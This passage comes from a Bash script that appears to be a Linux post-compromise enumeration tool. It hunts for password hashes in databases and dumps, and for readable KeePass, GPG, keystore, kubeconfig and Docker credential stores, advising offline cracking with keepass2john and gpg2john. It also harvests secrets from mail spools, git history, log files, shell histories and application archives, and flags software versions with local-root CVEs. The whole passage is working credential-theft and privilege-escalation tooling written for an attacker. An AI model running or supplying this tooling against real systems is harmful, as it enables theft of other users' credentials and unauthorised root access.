            dbo=$(grep -aoE "$HASH_RE" "$dbf" 2>/dev/null | sort -u | head -5)
        fi
        [ -n "$dbo" ] || continue
        DB_N=$((DB_N + 1))
        dbk=$(hash_kind "$dbo")
        dbm=$(for lu in $LOGIN_USERS $ME; do printf '%s\n' "$dbo" | grep -qiw -- "$lu" && printf '%s ' "$lu"; done)
        add_finding HIGH "Login data in a readable SQLite database: $dbf" \
            "$(ls -l "$dbf" 2>/dev/null | awk '{print $1, $3":"$4, $5" bytes"}')
$dbo${dbk:+
hash type: $dbk}${dbm:+
names that are also accounts on this box: $dbm}
$(reuse_hint)" \
            "sqlite3 $dbf .tables
sqlite3 $dbf .dump | head -80"
    done < <(timeout 20 find /var/www /opt /srv /home /usr/local /etc /var/lib /var/backups /tmp /var/tmp /mnt /root $EXTRA_ROOTS \
        -maxdepth 7 -xdev -type f -readable -size +0 -size -80000k \
        \( -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' -o -name '*.db3' -o -name '*.sqlite.bak' -o -name '*.db.bak' -o -name '*.kdb' \) \
        ! -path '/var/lib/dpkg/*' ! -path '/var/lib/apt/*' ! -path '/var/lib/command-not-found/*' ! -path '/var/lib/PackageKit/*' \
        ! -path '/var/lib/plocate/*' ! -path '/var/lib/mlocate/*' ! -path '/var/lib/systemd/*' ! -path '*/node_modules/*' \
        ! -path '/var/lib/snapd/*' ! -path '*/.cache/*' ! -path '/usr/local/lib/python*' ! -path '*/site-packages/*' \
        ! -path '/etc/alternatives/*' -printf '%T@ %p\n' 2>/dev/null | sort -rn | cut -d' ' -f2- | head -40)

    # password hashes sitting in readable text: dumps, .htpasswd, exports, configs
    HASH_N=0
    # shellcheck disable=SC2086
    while IFS= read -r hf; do
        [ -n "$hf" ] && [ "$HASH_N" -lt 6 ] || continue
        case "$hf" in /etc/shadow*|/etc/gshadow*|/etc/passwd*) continue ;; esac
        hh=$(grep -aE -m4 "$HASH_RE" "$hf" 2>/dev/null | cut -c1-190)
        [ -n "$hh" ] || continue
        HASH_N=$((HASH_N + 1))
        add_finding HIGH "Password hashes in a readable file: $hf" \
            "$(printf '%s\n' "$hh" | sed 's/^/  /')
hash type: $(hash_kind "$hh")
$(reuse_hint)" \
            "grep -aE '\\\$(2[aby]|1|5|6|apr1|argon2)' $hf | head"
    done < <(timeout 20 find /var/www /opt /srv /home /usr/local /etc /var/backups /var/lib /tmp /mnt /root $EXTRA_ROOTS \
        -maxdepth 6 -xdev -type f -readable -size +0 -size -20000k \
        \( -name '*.sql' -o -name '*.sql.*' -o -name '*.dump' -o -name '.htpasswd' -o -name 'htpasswd*' -o -name '*.htpasswd' \
        -o -name '*.json' -o -name '*.yml' -o -name '*.yaml' -o -name '*.csv' -o -name '*.txt' -o -name '*.bak' -o -name '*.old' \
        -o -name '*.conf' -o -name '*.ini' -o -name '*.php' -o -name '*.xml' -o -name '*.properties' -o -name '*.ldif' \
        -o -name 'users*' -o -name 'passwd*' -o -name 'shadow*' \) \
        ! -path '/var/lib/dpkg/*' ! -path '*/node_modules/*' ! -path '*/site-packages/*' ! -path '*/dist-packages/*' \
        ! -path '/usr/local/lib/scan/*' ! -path '*/third_party/*' ! -path '*/vendor/*' ! -path '/etc/ssl/*' \
        -newer /etc/os-release -print0 2>/dev/null | xargs -0 -r grep -lIaE "$HASH_RE" 2>/dev/null | head -12)
fi

# ======================= CREDENTIAL STORES =========================
# Password managers, keyrings and keystores: cracked offline with one
# master password, they hold every other password.
if [ "$IS_ROOT" -eq 0 ]; then
    # shellcheck disable=SC2086
    STORES=$(timeout 15 find /home /root /opt /srv /var/www /var/backups /etc /mnt /tmp /var/tmp /usr/local $EXTRA_ROOTS \
        -maxdepth 6 -xdev -readable \( -type f \( -name '*.kdbx' -o -name '*.kdb' -o -name '*.psafe3' -o -name '*.agilekeychain' \
        -o -name '*.jks' -o -name '*.keystore' -o -name '*.p12' -o -name '*.pfx' -o -name '*.ovpn' -o -name 'logins.json' \
        -o -name 'key4.db' -o -name 'Login Data' -o -name 'secring.gpg' -o -name 'private-keys-v1.d' -o -name '*.gpg' \
        -o -name '*.pgp' -o -name '*.asc' -o -name 'pswm' -o -name '*.vault' -o -name 'vault.yml' -o -name '*.kwallet' \
        -o -name '.git-credentials' -o -name '.netrc' -o -name '.pgpass' -o -name '.my.cnf' -o -name 'credentials.xml' \
        -o -name 'master.key' -o -name 'hudson.util.Secret' -o -name '*.keytab' -o -name 'krb5cc_*' -o -name '.erlang.cookie' \
        -o -name '.google_authenticator' \) -o -type d \( -name '.password-store' -o -name '.gnupg' -o -name '.mozilla' -o -name '.aws' \
        -o -name '.kube' -o -name '.azure' -o -name '.docker' \) \) \
        ! -path '/etc/ssl/*' ! -path '/usr/local/lib/*' ! -path '*/node_modules/*' ! -path '/etc/apt/*' ! -path '/usr/share/*' \
        ! -path "$HOME/.gnupg" ! -path "$HOME/.gnupg/*" ! -path '/etc/pki/*' ! -path '/etc/skel/*' ! -path '/etc/insights-client/*' \
        ! -path '/etc/crypto-policies/*' ! -path '/etc/rhsm/*' ! -path '/etc/yum*' ! -path '/etc/dnf/*' ! -path '/etc/ca-certificates/*' \
        -exec ls -ld {} + 2>/dev/null | grep -vE '/trusted\.gpg|/keyrings/|/apt/' | head -20)
    if [ -n "$STORES" ]; then
        ST_SEV=MED
        printf '%s\n' "$STORES" | awk -v me="$ME" '$3 != me' | grep -q . && ST_SEV=HIGH
        add_finding "$ST_SEV" "Password managers, keyrings and credential stores you can read" \
            "$(printf '%s\n' "$STORES" | cap_list 14)
.kdbx: keepass2john then crack. .gpg/.asc/.gnupg: gpg2john for the key passphrase. .jks/.p12:
keystore passwords. .git-credentials/.netrc/.pgpass/.my.cnf: plaintext logins. .aws/.kube/.docker:
cloud and cluster credentials. A store that belongs to someone else is theirs to lose." \
            "ls -la $(printf '%s\n' "$STORES" | head -1 | awk '{print $NF}')"
    fi

    # cluster and registry credentials
    for kt in /run/secrets/kubernetes.io/serviceaccount/token /var/run/secrets/kubernetes.io/serviceaccount/token; do
        [ -r "$kt" ] || continue
        add_finding HIGH "Kubernetes service-account token is readable" \
            "$kt
namespace: $(cat "${kt%/token}/namespace" 2>/dev/null)
API server: ${KUBERNETES_SERVICE_HOST:-(not in your environment)}:${KUBERNETES_SERVICE_PORT:-}
You are in a pod. What the token may do decides the next step (secrets, pod creation, exec)." \
            "kubectl auth can-i --list 2>/dev/null
cat ${kt%/token}/namespace"
        break
    done
    for kc in /etc/kubernetes/admin.conf /etc/rancher/k3s/k3s.yaml "$HOME/.kube/config" /root/.kube/config; do
        [ -r "$kc" ] && [ -s "$kc" ] && add_finding HIGH "Readable cluster admin config: $kc" "$(ls -l "$kc" 2>/dev/null)" "kubectl --kubeconfig $kc get nodes"
    done
    for dc in /home/*/.docker/config.json /root/.docker/config.json; do
        [ -r "$dc" ] && grep -q '"auth"' "$dc" 2>/dev/null || continue
        add_finding HIGH "Registry credentials in $dc" \
            "$(grep -oE '"[^"]+":[[:space:]]*\{[[:space:]]*"auth"' "$dc" 2>/dev/null | head -3)
The auth value is base64 of user:password." "cat $dc"
    done
fi

# ============================ MAIL =================================
MAIL_SEEN=" "
for mf in /var/mail/* /var/spool/mail/*; do
    [ -f "$mf" ] && [ -r "$mf" ] && [ -s "$mf" ] || continue
    [ -L "$mf" ] && continue
    mreal=$(readlink -f "$mf" 2>/dev/null)
    case "$MAIL_SEEN" in *" $mreal "*) continue ;; esac
    MAIL_SEEN="${MAIL_SEEN}$mreal "
    msub=$(grep -aE '^(Subject|From|To):' "$mf" 2>/dev/null | head -8 | cut -c1-120)
    mkey=$(grep -aniE 'passw|credential|login|secret|token|ssh|key|temporary|reset' "$mf" 2>/dev/null | grep -avE '^[0-9]+:(Received|Message-ID|X-|DKIM|Content-|MIME)' | head -5 | cut -c1-160)
    msev=MED; [ -n "$mkey" ] && msev=HIGH
    add_finding "$msev" "Readable mail spool: $mf" \
        "$(ls -l "$mf" 2>/dev/null | awk '{print $1, $3":"$4, $5" bytes"}')
$msub${mkey:+
lines worth reading:
$mkey}
Mail to local accounts often carries passwords, hints about scheduled jobs, and who does what." \
        "cat $mf"
done

# ================= SOFTWARE WITH KNOWN LOCAL FLAWS =================
# Version only; whether the build is patched is for you to confirm.
if [ "$IS_ROOT" -eq 0 ]; then
    VULN=""
    vnote() { VULN="${VULN}$1
"; }
    if command -v needrestart >/dev/null 2>&1 || [ -x /usr/sbin/needrestart ]; then
        v=$( { needrestart --version 2>/dev/null || /usr/sbin/needrestart --version 2>/dev/null; } | grep -oE '[0-9]+\.[0-9]+(\.[0-9]+)?' | head -1)
        [ -n "$v" ] && ver_lt "$v" "3.8" && vnote "needrestart $v < 3.8: CVE-2024-48990/48991/48992 (root runs it after apt; interpreter environment of your processes is trusted)"
    fi
    for rb in /usr/bin/runc /usr/sbin/runc /usr/local/bin/runc /usr/local/sbin/runc; do
        [ -x "$rb" ] || continue
        v=$("$rb" --version 2>/dev/null | grep -oE '[0-9]+\.[0-9]+\.[0-9]+' | head -1)
        [ -n "$v" ] && ver_lt "$v" "1.1.12" && oldver "runc $v < 1.1.12 ($rb): CVE-2024-21626 (container escape through a leaked file descriptor)"
        break
    done
    if [ -r /usr/lib/snapd/info ]; then
        v=$(grep -oE 'VERSION=[0-9.]+' /usr/lib/snapd/info 2>/dev/null | cut -d= -f2)
        if [ -n "$v" ]; then
            ver_lt "$v" "2.54.3" && oldver "snapd $v < 2.54.3: CVE-2021-44731 (snap-confine race, local root)"
            ver_lt "$v" "2.57.6" && ! ver_lt "$v" "2.54.3" && oldver "snapd $v < 2.57.6: CVE-2022-3328 (snap-confine must_mkdir_and_open race)"
        fi
    fi
    for sc in /usr/lib/snapd/snap-confine /usr/libexec/snapd/snap-confine; do
        [ -u "$sc" ] || continue
        tmpage=$(grep -hsE '^[dDqQ][[:space:]]+/tmp[[:space:]]' /etc/tmpfiles.d/*.conf /usr/lib/tmpfiles.d/tmp.conf 2>/dev/null | awk '$6 != "" && $6 != "-" {print $6; exit}')
        if [ -n "$tmpage" ] && [ ! -e /tmp/.snap ] && ! grep -qsE '^[xX][[:space:]]+/tmp/\.snap' /etc/tmpfiles.d/*.conf /usr/lib/tmpfiles.d/*.conf 2>/dev/null; then
            vnote "setuid snap-confine ($sc), /tmp cleaned by systemd-tmpfiles after $tmpage, and /tmp/.snap not present: the preconditions of CVE-2026-3888 (snap-confine / tmpfiles race, local root). snapd version: $(grep -oE 'VERSION=[^[:space:]]+' /usr/lib/snapd/info 2>/dev/null | cut -d= -f2). Check it against the fixed release for this distribution."
        fi
        break
    done
    if command -v logrotate >/dev/null 2>&1; then
        v=$(logrotate --version 2>&1 | grep -oE '[0-9]+\.[0-9]+\.[0-9]+' | head -1)
        lrp=$(ps -eo user=,args= 2>/dev/null | awk '$1=="root"' | grep -E '[l]ogrotate' | head -2 | cut -c1-150)
        lrd=$( { find "$HOME" -maxdepth 4 -xdev -type f -name '*.log*' 2>/dev/null | sed 's#/[^/]*$##'
                 printf '%s\n' "$WDIRS" | awk '{print $NF}' | while IFS= read -r wd; do ls "$wd"/*.log >/dev/null 2>&1 && printf '%s\n' "$wd"; done; } | sort -u | head -5 | tr '\n' ' ')
        lrhit=""
        for d in $lrd; do grep -rqsF -- "$d/" /etc/logrotate.conf /etc/logrotate.d 2>/dev/null && lrhit="$lrhit$d "; done
        if [ -n "$v" ] && ! ver_lt "3.18.0" "$v" && [ -n "$lrd" ] && [ -z "$lrhit" ]; then
            oldver "logrotate $v: logrotten race, only if root rotates a log in a directory you control (none found in /etc/logrotate.d)"
        elif [ -n "$v" ] && ! ver_lt "3.18.0" "$v" && [ -n "$lrd" ]; then
            lrd="$lrhit"
            vnote "logrotate $v (3.18.0 and older): rotation of a log in a directory you control is a race that plants a root-owned file elsewhere (logrotten). Log directories you control: $lrd${lrp:+
    root runs it: $lrp}"
        fi
    fi
    if command -v screen >/dev/null 2>&1; then
        v=$(screen --version 2>/dev/null | grep -oE '[0-9]+\.[0-9]+\.[0-9]+' | head -1)
        [ "$v" = "4.5.0" ] && vnote "screen 4.5.0: CVE-2017-5618 (setuid screen writes its logfile as root)"
    fi
    for mb in /usr/bin/magick /usr/local/bin/magick /usr/bin/convert; do
        [ -x "$mb" ] || continue
        v=$("$mb" -version 2>/dev/null | grep -oE 'ImageMagick [0-9]+\.[0-9]+\.[0-9]+-[0-9]+' | head -1 | cut -d' ' -f2)
        [ -n "$v" ] && ver_lt "${v/-/.}" "7.1.1.36" && case "$v" in 7.*) vnote "ImageMagick $v < 7.1.1-36: CVE-2024-41817 (loads libraries and config from the current directory; matters when root runs it in a directory you can write)" ;; esac
        break
    done
    if [ -r /etc/os-release ]; then
        osv=$(grep -E '^(ID|VERSION_ID)=' /etc/os-release 2>/dev/null | tr -d '"' | tr '\n' ' ')
        case "$osv" in
            *"ID=ubuntu"*"VERSION_ID=14."*|*"ID=ubuntu"*"VERSION_ID=16."*|*"ID=ubuntu"*"VERSION_ID=18."*|*"ID=debian"*"VERSION_ID=8"*|*"ID=debian"*"VERSION_ID=9"*|*"ID=centos"*"VERSION_ID=6"*|*"ID=centos"*"VERSION_ID=7"*)
                oldver "end-of-life release ($osv), kernel $(uname -r)" ;;
        esac
    fi
    [ -n "$OLDVER" ] && add_finding INFO "Old versions with public exploits (last resort, version string only)" \
        "$(printf '%s' "$OLDVER" | grep -v '^$' | sort -u | cut -c1-110 | sed 's/^/  /')" ""
    [ -n "$VULN" ] && add_finding HIGH "Installed software in a known-vulnerable version range" \
        "$(printf '%s' "$VULN" | grep -v '^$' | sed 's/^/  /')
Compared by version string only. Distributions backport fixes without changing it, so confirm
against the package changelog before relying on any of these." \
        "$(case "$PKG_MGR" in rpm) echo "rpm -q logrotate runc sudo polkit 2>/dev/null" ;; *) echo "dpkg -l needrestart runc snapd sudo policykit-1 logrotate 2>/dev/null | grep '^ii'" ;; esac)
uname -a"
fi

# ================ ARCHIVES THAT HOLD APPLICATION CONFIG ============
# A Java application's database password lives inside its jar/war.
if [ "$IS_ROOT" -eq 0 ] && { command -v unzip >/dev/null 2>&1 || command -v python3 >/dev/null 2>&1; }; then
    JAR_N=0
    zlist() { if command -v unzip >/dev/null 2>&1; then timeout 8 unzip -Z1 "$1" 2>/dev/null; else timeout 8 python3 -I -c 'import sys,zipfile; print("\n".join(zipfile.ZipFile(sys.argv[1]).namelist()))' "$1" 2>/dev/null; fi; }
    zcat1() { if command -v unzip >/dev/null 2>&1; then timeout 5 unzip -p "$1" "$2" 2>/dev/null; else timeout 5 python3 -I -c 'import sys,zipfile; sys.stdout.write(zipfile.ZipFile(sys.argv[1]).read(sys.argv[2]).decode("utf-8","replace"))' "$1" "$2" 2>/dev/null; fi; }
    # shellcheck disable=SC2086
    while IFS= read -r jf; do
        [ -n "$jf" ] && [ "$JAR_N" -lt 5 ] || continue
        jmem=$(zlist "$jf" | grep -E '(^|/)(application[^/]*\.(properties|ya?ml)|[^/]*\.properties|hibernate\.cfg\.xml|context\.xml|persistence\.xml|[^/]*-ds\.xml|\.env|config\.(json|ya?ml|php)|settings\.py|web\.xml)$' | head -12)
        [ -n "$jmem" ] || continue
        jhit=""
        while IFS= read -r jm; do
            [ -n "$jm" ] || continue
            jh=$(zcat1 "$jf" "$jm" | grep -inE "$CRED_RE" | grep -vEi "$NOISE_RE" | head -4 | cut -c1-170)
            [ -n "$jh" ] && jhit="${jhit}$jm:
$(printf '%s\n' "$jh" | sed 's/^/    /')
"
        done <<< "$jmem"
        [ -n "$jhit" ] || continue
        JAR_N=$((JAR_N + 1))
        add_finding HIGH "Credentials inside an application archive: $jf" \
            "$jhit$(reuse_hint)" "unzip -l $jf | grep -iE 'properties|yml|xml'"
    done < <( { ps -eo args= 2>/dev/null | grep -oE '(/[^ ]+|[^ /]+)\.(jar|war)' | while IFS= read -r j; do
                    case "$j" in /*) printf '%s\n' "$j" ;; *) for pc in /proc/[0-9]*/cwd; do [ -e "$pc/$j" ] && { readlink -f "$pc/$j"; break; }; done ;; esac; done
                timeout 15 find /opt /srv /home /var/www /usr/local /var/lib /app /apps /data $EXTRA_ROOTS -maxdepth 5 -xdev -type f -readable \
                    \( -name '*.jar' -o -name '*.war' -o -name '*.ear' \) -size -120000k ! -path '*/lib/*' ! -path '*/libs/*' \
                    ! -path '*/.m2/*' ! -path '*/.gradle/*' ! -path '*/jre/*' ! -path '*/jdk*' ! -path '*/maven*' ! -path '*/gradle*' 2>/dev/null
              } | awk '!seen[$0]++' | head -12)
fi

# ================= GIT HISTORY, LOGS, WEB SERVER SITES =============
if [ "$IS_ROOT" -eq 0 ]; then
    # Repositories you can read: what was committed once is still in the history.
    GIT_LIST=""
    GIT_N=0
    # shellcheck disable=SC2086
    while IFS= read -r gd; do
        [ -n "$gd" ] && [ -r "$gd/HEAD" ] || continue
        grepo=${gd%/.git}
        GIT_LIST="${GIT_LIST}$grepo  (owner $(stat -c '%U' "$gd" 2>/dev/null))
"
        command -v git >/dev/null 2>&1 || continue
        [ "$GIT_N" -lt 4 ] || continue
        gh=$(timeout 10 git -c safe.directory='*' --git-dir="$gd" log -p -n 80 --no-color --all 2>/dev/null \
            | grep -aE '^[-+][^-+]' | sed 's/^\([-+]\)[[:space:]]*/\1/' | grep -aiE "^[-+]($CODE_CRED_RE)|BEGIN [A-Z ]*PRIVATE KEY" | grep -avEi "$NOISE_RE" | sort -u | head -5 | cut -c1-170)
        [ -n "$gh" ] || continue
        GIT_N=$((GIT_N + 1))
        add_finding HIGH "Secrets in the git history of $grepo" \
            "$(printf '%s\n' "$gh" | sed 's/^/  /')
Lines starting with - were removed from the files later but are still in the history.
$(reuse_hint)" \
            "git --git-dir=$gd log --oneline --all | head -20
git --git-dir=$gd log -p --all | grep -iE 'passw|secret|token|PRIVATE KEY' | head -40"
        # a repository of yours that root works in: its hooks and config run as root
        if [ -O "$gd" ]; then
            gproc=$(printf '%s\n%s\n' "$PS_ROOT_ARGS" "$L1" | grep -F -- "$grepo" | head -2 | cut -c1-200)
            [ -n "$gproc" ] && add_finding CRIT "root runs something in a git repository you own: $grepo" \
                "$gproc
If that job runs git here (commit, pull, status), the repository's hooks and config settings
(core.fsmonitor, core.sshCommand, core.hooksPath) are run by it, as root." \
                "ls -la $gd/hooks
cat $gd/config"
        fi
    done < <(timeout 15 find /opt /srv /var/www /home /usr/local /var/lib /etc /root /mnt /tmp $EXTRA_ROOTS -maxdepth 6 -xdev -type d \
        \( -name .git -o -name '*.git' \) ! -path '*/node_modules/*' ! -path '*/.cache/*' ! -path '*/.cargo/*' ! -path '*/go/pkg/*' \
        ! -path '/usr/local/lib/*' 2>/dev/null | head -25)
    [ -n "$GIT_LIST" ] && add_finding INFO "Git repositories you can read" \
        "$(printf '%s' "$GIT_LIST" | cap_list 10)
The history can hold credentials, keys and config that were later removed from the files." \
        "git --git-dir=$(printf '%s' "$GIT_LIST" | head -1 | awk '{print $1}')/.git log --oneline --all | head -20"

    # A password typed into the username field of a login prompt gets logged in clear.
    LOGPW=$( { timeout 10 find "$HOME" /home /var/www /opt /srv /var/log $EXTRA_ROOTS -maxdepth 5 -xdev -type f -readable -size +0 -size -20000k \
            \( -name '*.log' -o -name '*.log.[0-9]' -o -name 'auth.log*' -o -name 'secure*' -o -name 'access.log*' -o -name 'error.log*' \) \
            ! -path '*/node_modules/*' -print0 2>/dev/null \
        | xargs -0 -r grep -aHoiE '(failed password for (invalid user )?|invalid user |login failure for |authentication failure.*user=|failed login (for|from user) |unknown user |user not found: ?)[^[:space:]]{6,}|[?&](pass(word|wd)?|pwd|token|secret|api_?key)=[^&[:space:]"]{4,}' 2>/dev/null; } \
        | awk -F: '{
            f = $1; v = $0; sub(/^[^:]*:/, "", v); n = split(v, w, /[ =]/); cand = w[n]
            # a username with a digit and a capital or symbol, or a query-string secret, is probably a password
            if (v ~ /[?&]/ || (cand ~ /[0-9]/ && (cand ~ /[A-Z]/ || cand ~ /[^A-Za-z0-9._-]/))) print f ": " v
          }' | sort -u | head -8)
    [ -n "$LOGPW" ] && add_finding HIGH "Possible passwords in log files" \
        "$(printf '%s\n' "$LOGPW" | cut -c1-200 | sed 's/^/  /')
Either a secret passed in a URL, or a login attempt where the 'user name' looks like a password
someone typed into the wrong field. The real user of that password logged in right after.
$(reuse_hint)" \
        "grep -aiE 'failed|invalid user|failure' $(printf '%s\n' "$LOGPW" | head -1 | cut -d: -f1) | head -20"

    # Web server sites: which account each one runs as, and names that only resolve locally.
    WEBCONF=$(grep -rnsE '^[[:space:]]*(AssignUserId|SuexecUserGroup|ServerName|ServerAlias|DocumentRoot|<VirtualHost|Listen|ProxyPass|proxy_pass|server_name|listen|root|fastcgi_pass|user)[[:space:]]' \
        /etc/apache2/sites-enabled /etc/apache2/conf-enabled /etc/apache2/ports.conf /etc/httpd/conf.d /etc/httpd/conf/httpd.conf \
        /etc/nginx/sites-enabled /etc/nginx/conf.d /etc/nginx/nginx.conf 2>/dev/null \
        | grep -vE ':[0-9]+:[[:space:]]*#' | sed -E 's#^/etc/(apache2|httpd|nginx)/##' | tr -s ' \t' ' ' | head -40)
    HOSTS_X=$(grep -vE '^[[:space:]]*(#|$)|localhost|ip6-|^::1|^ff0|^fe00' /etc/hosts 2>/dev/null | head -6)
    if [ -n "$WEBCONF" ]; then
        WSEV=INFO
        printf '%s\n' "$WEBCONF" | grep -qiE 'AssignUserId|SuexecUserGroup|127\.0\.0\.1|localhost' && WSEV=MED
        add_finding "$WSEV" "Web server sites (who they run as, internal-only sites)" \
            "$(printf '%s\n' "$WEBCONF" | cap_list 24)${HOSTS_X:+
names in /etc/hosts:
$(printf '%s\n' "$HOSTS_X" | sed 's/^/  /')}
AssignUserId / SuexecUserGroup / a php-fpm pool user means code in that site runs as that account:
write access to its document root is a way to that account. Sites bound to 127.0.0.1 or to a
name that only /etc/hosts knows are not visible from outside." \
            "ls -la /etc/apache2/sites-enabled /etc/nginx/sites-enabled 2>/dev/null
cat /etc/hosts"
    elif [ -n "$HOSTS_X" ]; then
        add_finding INFO "Extra host names in /etc/hosts" "$HOSTS_X
Names that resolve only on this box usually belong to internal sites or other hosts worth a look." "cat /etc/hosts"
    fi
fi

HIST_DONE=""
# ==================== FILES A GROUP OPENS FOR YOU ==================
# Not world-readable, but readable by you: reached through a group or an
# ACL. Somebody decided these should not be public.
if [ "$IS_ROOT" -eq 0 ] && [ -n "$GRP_READ" ]; then
    add_finding MED "Files you can read although they are not world-readable" \
        "$(printf '%s\n' "$GRP_READ" | while IFS= read -r gf; do ls -l "$gf" 2>/dev/null | awk '{printf "%s %s:%s ", $1, $3, $4; for (i = 9; i <= NF; i++) printf "%s ", $i; print ""}'; done | cap_list 16)
Access comes from a group you are in or from an ACL. Configs, keys, backups and boot images
(an initrd can hold disk keys and keyscripts) that are kept from the public are worth opening first." \
        "id
ls -l $(printf '%s\n' "$GRP_READ" | head -3 | tr '\n' ' ')"
fi

# Files guarded by a group you are not in: who you would need to become.
if [ "$IS_ROOT" -eq 0 ]; then
    MYG_RE=$(printf '%s' "$MY_GROUPS" | tr ' ' '|')
    # shellcheck disable=SC2086
    OG=$(timeout 15 find /etc /opt /srv /var/www /usr/local /home /boot /var/backups /mnt $EXTRA_ROOTS -xdev -maxdepth 5 \( -type f -o -type d \) \
        ! -group root ! -perm -o+r -perm -g+r ! -path '*/.cache/*' ! -path '*/node_modules/*' -printf '%g\t%M %u:%g %p\n' 2>/dev/null \
        | grep -vE "^($MYG_RE|shadow|adm|ssl-cert|mail|utmp|tty|disk|crontab|messagebus|systemd-journal|systemd-network|systemd-resolve|polkitd|_ssh|ssh|syslog|lp|dip|root|nogroup|daemon|Debian-exim|postfix|postdrop|bind|ntp|mlocate|plocate|lpadmin|sasl|[0-9]+)	" \
        | awk -F'\t' '{ c[$1]++; if (c[$1] <= 3) print }' | head -24)
    if [ -n "$OG" ]; then
        OG_OUT=""
        for og in $(printf '%s\n' "$OG" | cut -f1 | sort -u | head -8); do
            ogid=$(awk -F: -v g="$og" '$1==g {print $3}' /etc/group 2>/dev/null)
            ogm=$( { awk -F: -v g="$og" '$1==g {print $4}' /etc/group 2>/dev/null | tr ',' '\n'; awk -F: -v i="$ogid" '$4==i {print $1}' /etc/passwd 2>/dev/null; } | grep -v '^$' | sort -u | tr '\n' ' ')
            OG_OUT="${OG_OUT}group $og  (members: ${ogm:-none listed})
$(printf '%s\n' "$OG" | awk -F'\t' -v g="$og" '$1==g {print "    " $2}')
"
        done
        add_finding INFO "Files guarded by a group you are not in" \
            "$OG_OUT
Becoming one of the listed members opens these. Where a service account is the member, the
service is the way to it." \
            "getent group $(printf '%s\n' "$OG" | cut -f1 | sort -u | head -4 | tr '\n' ' ')"
    fi
fi

# ===================== NAME RESOLUTION FILES =======================
if [ "$IS_ROOT" -eq 0 ]; then
    for nf in /etc/hosts /etc/resolv.conf /etc/nsswitch.conf; do
        nw=$(why_writable "$nf") || continue
        add_finding HIGH "You can change name resolution: $nf" \
            "$nf: $nw
A privileged job that fetches from a host name (curl/wget piped into a shell, a package or
update source, a mount, an API call) can be pointed at an address you control.
Look for such jobs among the root-run scripts and cron entries." \
            "ls -l $nf
grep -rnE 'curl|wget|https?://' /etc/cron* /usr/local/bin /opt 2>/dev/null | head -20"
    done
fi

# ========================= D-BUS POLICY ============================
# A policy file decides which account may call which methods of a service
# on the system bus. Those services usually run as root.
if [ "$IS_ROOT" -eq 0 ]; then
    for df in /etc/dbus-1/system.d/*.conf /usr/share/dbus-1/system.d/*.conf /usr/local/share/dbus-1/system.d/*.conf; do
        [ -f "$df" ] && [ -r "$df" ] || continue
        is_packaged "$df" && continue
        dl=$(grep -nE '<policy|<allow|<deny' "$df" 2>/dev/null | head -12 | cut -c1-160)
        [ -n "$dl" ] || continue
        dsev=MED
        grep -qE "policy[[:space:]]+user=\"$ME\"|policy[[:space:]]+context=\"default\"" "$df" 2>/dev/null && grep -qE '<allow' "$df" 2>/dev/null && dsev=HIGH
        for g in $MY_GROUPS; do grep -q "policy[[:space:]]*group=\"$g\"" "$df" 2>/dev/null && dsev=HIGH; done
        dname=$(grep -oE '(own|send_destination)="[^"]+"' "$df" 2>/dev/null | head -1 | cut -d'"' -f2)
        dsvc=$(grep -lsF -- "$dname" /usr/share/dbus-1/system-services/* /etc/dbus-1/system-services/* 2>/dev/null | head -1)
        add_finding "$dsev" "D-Bus system policy added by hand: $df" \
            "$(printf '%s\n' "$dl" | sed 's/^/  /')${dsvc:+
service: $(grep -hE '^(Exec|User)=' "$dsvc" 2>/dev/null | tr '\n' ' ')}
The policy names who may talk to this bus service. If that is you, or an account you can
become, the methods it offers are run by the service's account, usually root: read what
the service does with its arguments." \
            "cat $df
busctl list 2>/dev/null | grep -F '${dname:-xxx}'"
    done
fi

# ============== PASSWORDS TYPED AT THE SHELL PROMPT ================
# A password typed when the prompt had already returned lands in the
# history as if it were a command, right after su / sudo / ssh.
for hf in "$HOME"/.bash_history "$HOME"/.zsh_history "$HOME"/.ash_history "$HOME"/.sh_history /home/*/.bash_history /home/*/.zsh_history /root/.bash_history; do
    [ -f "$hf" ] && [ -r "$hf" ] && [ -s "$hf" ] || continue
    case "$HIST_DONE" in *" $hf "*) continue ;; esac
    HIST_DONE="$HIST_DONE $hf "
    hp=$(awk '{ line = $0; sub(/^: [0-9]+:[0-9]+;/, "", line) }
        prev ~ /^(su|sudo|ssh|mysql|passwd|scp|ftp|telnet|psql|su -|sudo -i|sudo su|sudo -s)( |$)/ && line !~ / / && length(line) >= 6 && line !~ /^[a-z\/.-]+$/ {
            print NR ": " line "    <- typed right after: " prev }
        { prev = line }' "$hf" 2>/dev/null | head -4)
    [ -n "$hp" ] || continue
    add_finding HIGH "Possible password typed at the shell prompt: $hf" \
        "$(printf '%s\n' "$hp" | cut -c1-170 | sed 's/^/  /')
A single word that is not a command, entered right after su/sudo/ssh: most likely the password
for that command, typed after the prompt had already given up.
$(reuse_hint)" \
        "cat $hf"
done

# ============= CUSTOM SCRIPTS THAT ROOT RUNS: READ THEM ============
if [ "$IS_ROOT" -eq 0 ] && [ -n "$CUSTOM_ROOT_SCRIPTS" ]; then
    add_finding MED "Custom scripts that root runs (nothing in them is writable by you, but read the logic)" \
        "$(printf '%s' "$CUSTOM_ROOT_SCRIPTS" | head -60)
Paths they use that you can write are reported separately. What remains is logic: an archive
unpacked from a shared directory, a file made as one user and then used as root, a pause
between creating and using a file, a download piped into a shell, a wildcard." \
        "$(printf '%s' "$CUSTOM_ROOT_SCRIPTS" | grep -v '^  ' | head -3 | awk '{print "cat " $1}')"
fi

# ====================== BACKUPS / INTERESTING ======================
BACKUPS=$(timeout 20 find /opt /srv /tmp /var/backups /backup /backups /home -maxdepth 4 \
    -type f -size +0c \( -name "*.zip" -o -name "*.tar*" -o -name "*.gz" -o -name "*.bz2" \
    -o -name "*.bak" -o -name "*.old" -o -name "*.backup" -o -name "*.sql" \
    -o -name "*.db" -o -name "*.sqlite" -o -name "*.kdbx" \) -readable 2>/dev/null \
    | grep -vE '^/var/backups/(dpkg\.|apt\.extended_states|alternatives\.tar)|^/tmp/gtfo\.' \
    | grep -vEi '/(changes|changelog|news|history|readme|licen[sc]e|copying|authors|todo)[^/]*$' \
    | while IFS= read -r _bf; do
          # an archive of yours inside a source tree is build material, not a backup
          if [ -O "$_bf" ]; then
              case "$_bf" in *.tar*|*.gz|*.bz2|*.zip)
                  _bd=$(dirname "$_bf")
                  for _sd in "$_bd" "$(dirname "$_bd")"; do
                      if [ -e "$_sd/configure" ] || [ -e "$_sd/Makefile" ] || [ -e "$_sd/CMakeLists.txt" ] || [ -e "$_sd/package.json" ] || [ -e "$_sd/setup.py" ]; then
                          continue 2
                      fi
                  done ;;
              esac
          fi
